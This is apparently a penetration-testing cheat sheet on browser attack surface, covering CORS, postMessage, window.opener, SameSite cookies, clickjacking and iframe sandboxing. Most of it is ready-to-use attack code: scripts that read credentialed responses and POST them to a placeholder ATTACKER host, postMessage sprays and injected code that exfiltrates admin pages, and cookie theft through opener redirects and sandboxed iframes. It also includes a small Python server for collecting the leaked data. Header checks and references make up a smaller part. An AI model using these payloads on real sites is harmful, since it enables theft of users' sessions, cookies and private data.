# Browser Security

Browser-side attack surface: CORS, postMessage, cross-window access, SameSite cookies, clickjacking, and security headers. For XSS payloads and CSP bypasses see [XSS](xss.md).

## CORS

CORS controls whether a cross-origin page can read responses. A permissive `Access-Control-Allow-Origin` only matters when the browser sends credentials or the response contains non-public data.

Probe origins:

```bash
curl -si http://HOST/api/me -H 'Origin: https://ATTACKER'
curl -si http://HOST/api/me -H 'Origin: null'
curl -si http://HOST/api/me -H 'Origin: https://HOST.ATTACKER'
curl -si http://HOST/api/me -H 'Origin: https://ATTACKER.HOST'
curl -si http://HOST/api/me -H 'Origin: https://sub.HOST'
curl -si http://HOST/api/me -H 'Origin: http://HOST'
```

Bad signs:

```http
Access-Control-Allow-Origin: https://ATTACKER
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: null
Access-Control-Allow-Origin: *
```

Notes:

- `Access-Control-Allow-Origin: *` is not readable with `credentials: "include"` by browser rules, but may expose unauthenticated sensitive data or API keys.
- Reflecting arbitrary `Origin` with `Access-Control-Allow-Credentials: true` allows credential theft.
- Trusting `null` allows sandboxed iframes or `data:`/file contexts to read responses.
- Broken allowlists are common: prefix/suffix checks (`HOST.ATTACKER`, `ATTACKER.HOST`), regex with unescaped `.`, `http://` vs `https://`, missing port check, and `Origin: https://HOST@ATTACKER`.
- Cookies must also be sent. Check `SameSite` behavior and whether the target uses cookie auth or Authorization headers.

Preflight check:

```bash
curl -si -X OPTIONS http://HOST/api/me \
  -H 'Origin: https://ATTACKER' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: authorization,content-type'
```

Credential exfil:

```html
<script>
fetch("https://HOST/api/me", {credentials:"include"})
  .then(r=>r.text())
  .then(x=>fetch("https://ATTACKER/", {method:"POST", body:x}))
</script>
```

Also test:

```js
fetch("https://HOST/api/me", {method:"POST", credentials:"include", headers:{"Content-Type":"application/json"}, body:"{}"})
```

If the endpoint reflects `Origin` and supports credentialed requests, the browser will send the victim's cookies and allow reading the response.

## postMessage

Find listeners in DevTools:

```js
getEventListeners(window).message
```

Look for missing `event.origin` checks, loose `indexOf`/`includes` checks, wildcard `postMessage(..., "*")`, and dangerous sinks (`location`, `eval`, `innerHTML`, `document.write`, `postMessage` forwarding).

Spray:

```html
<iframe id=f src="https://HOST/"></iframe>
<script>
setTimeout(()=>{
  for (const x of [
    "admin",
    {"role":"admin"},
    {"type":"login","token":"x"},
    {"type":"debug","url":"https://ATTACKER/x.js"},
    {"type":"exec","cmd":"id"}
  ]) f.contentWindow.postMessage(x, "*")
}, 1000)
</script>
```

Listen for leaks:

```html
<script>
onmessage = e => fetch("https://ATTACKER/", {
  method:"POST",
  body: JSON.stringify({origin:e.origin,data:e.data})
})
</script>
```

Top-level popup for `SameSite=Lax` bot cookies:

```html
<script>
const w = open("https://HOST/vulnerable")
setInterval(() => {
  w.postMessage({
    type: "debug",
    code: "fetch('/admin').then(r=>r.text()).then(t=>fetch('https://ATTACKER/',{method:'POST',body:t}))"
  }, "*")
}, 500)
</script>
```

Check whether the listener uses `event.source` weakly, handles structured objects, or accepts events from any origin. If the page posts a secret to `*`, listen from an attacker frame:

```html
<iframe id=f src="https://HOST/page"></iframe>
<script>
onmessage = e => fetch("https://ATTACKER/", {method:"POST", body:e.data})
</script>
```

Tiny leak server:

```python
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("content-length", "0"))
        print(self.rfile.read(n).decode(errors="replace"), flush=True)
        self.send_response(204)
        self.end_headers()

ThreadingHTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

## window.opener

Reverse tabnabbing:

```html
<a target=_blank href="https://ATTACKER/">open</a>
```

Attacker page:

```html
<script>
if (opener) opener.location = "https://ATTACKER/?c=" + encodeURIComponent(document.cookie)
</script>
```

Cross-window reads work only when the opener relationship exists and the browsers consider the pages same-origin (same origin or relaxed `document.domain`). Check whether `rel="noopener"`, `Cross-Origin-Opener-Policy`, or `window.open(..., "noopener")` is missing.

Test opener properties:

```js
if (window.opener) {
  console.log(opener.location.href)
  console.log(opener.document.cookie)
  opener.postMessage({type:"debug"}, "*")
}
```

## SameSite

Quick behavior reference:

```text
SameSite=None     sent cross-site; requires Secure
SameSite=Lax      sent on top-level GET navigations, not cross-site subrequests/POST
SameSite=Strict   not sent on cross-site requests
No attribute      browser-dependent (often Lax-by-default in modern Chromium)
```

Top-level navigation trick for Lax cookies:

```html
<script>
open("https://HOST/admin")
setTimeout(()=>location="https://HOST/action?x=1", 1000)
</script>
```

Top-level GET can carry `SameSite=Lax` cookies. This is useful for OAuth redirects, CSRF via GET, and postMessage targets that must be opened as a top-level window.

Inspect cookies:

```bash
curl -si http://HOST/ | grep -i set-cookie
```

Look for missing `Secure`, `HttpOnly`, `SameSite`, overly broad `Domain`, and `Path=/`.

## Clickjacking

Check framing protections:

```bash
curl -sI http://HOST/ | grep -iE 'x-frame-options|content-security-policy'
```

If neither `X-Frame-Options: DENY/SAMEORIGIN` nor CSP `frame-ancestors` blocks framing, build a PoC:

```html
<style>
iframe { width: 100%; height: 100%; opacity: 0.1; position: absolute; top: 0; left: 0; }
</style>
<iframe src="https://HOST/action"></iframe>
```

Useful tricks:

- Overlay a transparent iframe over a clickable decoy button.
- Use `pointer-events` and CSS transforms to align a sensitive button.
- Combine with URL parameters that prefill forms or trigger actions.
- For drag-and-drop or multi-click actions, use `window.open` or multiple frames.
- If CSP has `frame-ancestors 'self'`, framing still works from same-origin pages (XSS or subdomain takeover may help).

## Sandbox Checks

```html
<iframe sandbox="allow-scripts allow-forms allow-same-origin" srcdoc="<script>fetch('https://ATTACKER/?c='+document.cookie)</script>"></iframe>
```

Test what an iframe can access:

```js
const f = document.querySelector("iframe")
f.contentWindow.location.href
f.contentWindow.document.cookie
```

`sandbox="allow-scripts allow-same-origin"` together removes most sandbox isolation. Without `allow-same-origin`, the frame gets an opaque origin (`null`), which is useful for testing `Origin: null` CORS and postMessage checks.

## Security Headers

Inspect response headers:

```bash
curl -sI http://HOST/ | grep -iE 'content-security-policy|x-frame-options|referrer-policy|permissions-policy|cross-origin|strict-transport|set-cookie'
```

Useful checks:

```text
Content-Security-Policy: default-src, script-src, frame-ancestors, base-uri, object-src
X-Frame-Options: DENY / SAMEORIGIN
Referrer-Policy: no-referrer / same-origin / strict-origin-when-cross-origin
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin / same-site
Strict-Transport-Security: max-age=...
X-Content-Type-Options: nosniff
```

Missing `X-Content-Type-Options: nosniff` can enable MIME sniffing of uploaded files. Missing `frame-ancestors` enables clickjacking. Weak `Referrer-Policy` can leak URLs containing tokens to attacker origins.

## References

- [PortSwigger: CORS](https://portswigger.net/web-security/cors)
- [PortSwigger: DOM-based vulnerabilities](https://portswigger.net/web-security/dom-based)
- [MDN: Cross-Origin Resource Sharing](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)
- [MDN: Window.postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage)
- [OWASP: Clickjacking Defense](https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html)
- [OWASP: SameSite cookies](https://cheatsheetseries.owasp.org/cheatsheets/Transport_Layer_Security_Cheat_Sheet.html)
